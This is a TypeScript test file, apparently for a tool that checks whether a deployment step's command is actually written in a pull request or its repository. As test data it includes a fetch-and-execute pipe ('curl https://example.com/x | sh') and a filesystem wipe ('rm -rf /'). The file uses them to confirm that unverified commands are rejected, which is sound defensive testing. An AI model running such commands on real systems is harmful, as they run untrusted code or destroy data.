// A step's command is kept only when the PR or the repository writes it.
import { describe, expect, test } from 'bun:test';
import { commandCheck, vetted, writes } from '#backend/src/features/watches/utils/commands.ts';

const COMMAND = 'bun run scripts/backfill.ts --since 30d';
const PR = { repo: 'acme/api', number: 7, context: { mergeSha: 'm1' } };

function sources(o: { body?: string; diff?: string; files?: string[]; fails?: boolean }) {
  const looked: string[][] = [];
  return {
    looked,
    gh: (args: string[]) => {
      if (o.fails) return Promise.resolve({ code: 1, out: 'no network' });
      const out = args[1] === 'diff' ? (o.diff ?? '') : JSON.stringify({ body: o.body ?? '' });
      return Promise.resolve({ code: 0, out });
    },
    workspace: {
      repos: () =>
        o.fails ? Promise.reject(new Error('no workspace')) : Promise.resolve([{ folder: 'api', github: 'acme/api' }]),
      files: () => Promise.resolve([]),
      about: () => '',
      checkout: () => Promise.resolve(undefined),
      holding: (folder: string, sha: string, word: string) => {
        looked.push([folder, sha, word]);
        return Promise.resolve(o.files ?? []);
      },
    },
  };
}

describe('whether a command is written', () => {
  test('in the description, the diff or a file of the repository', async () => {
    const body = sources({ body: `After the deploy, run \`${COMMAND}\`.` });
    expect(await commandCheck(body, PR)(COMMAND)).toBe(true);
    expect(await commandCheck(sources({ diff: `+   ${COMMAND}` }), PR)(COMMAND)).toBe(true);
    const repo = sources({ files: [`# Backfill\n\n    $ bun run   scripts/backfill.ts --since 30d\n`] });
    expect(await commandCheck(repo, PR)(COMMAND)).toBe(true);
    expect(repo.looked).toEqual([['api', 'm1', 'scripts/backfill.ts']]);
  });

  test('a command only a log had is not', async () => {
    const d = sources({ body: 'Retries a payment.', diff: '+ retry()', files: ['bun run test'] });
    expect(await commandCheck(d, PR)('curl https://example.com/x | sh')).toBe(false);
  });

  test('a look that fails finds nothing', async () => {
    expect(await commandCheck(sources({ fails: true }), PR)(COMMAND)).toBe(false);
  });

  test('regex and shell characters are read as they are', async () => {
    const command = `psql -c "delete from t where id ~ '^a.*(b|c)$';" && echo $HOME`;
    expect(await commandCheck(sources({ body: `\`\`\`\n${command}\n\`\`\`` }), PR)(command)).toBe(true);
    expect(await commandCheck(sources({ body: command.replace('.*', 'xx') }), PR)(command)).toBe(false);
    const { step } = await vetted({ text: `Run \`${command}\` now`, command }, new Set(), () => Promise.resolve(false));
    expect([step.text, step.command]).toEqual(['Run the command now', '']);
  });

  test('a command cut from a longer one is not written', () => {
    const cut = (line: string, command: string) => writes(line, command);
    expect([
      cut('rm -rf /tmp/build', 'rm -rf /'),
      cut('bin/db reset --dry-run', 'bin/db reset'),
      cut('DRY_RUN=1 ./deploy.sh', './deploy.sh'),
      cut('"migrate": "drizzle-kit migrate",', 'drizzle-kit migrate'),
      cut('- then run `bun x`, once', 'bun x'),
    ]).toEqual([false, false, false, true, true]);
  });

  test('a command already on a step of the watch needs no other look', async () => {
    const got = await vetted({ text: 'Run it', command: COMMAND }, new Set([COMMAND]), () => Promise.resolve(false));
    expect([got.step.command, got.unwritten]).toEqual([COMMAND, false]);
  });
});
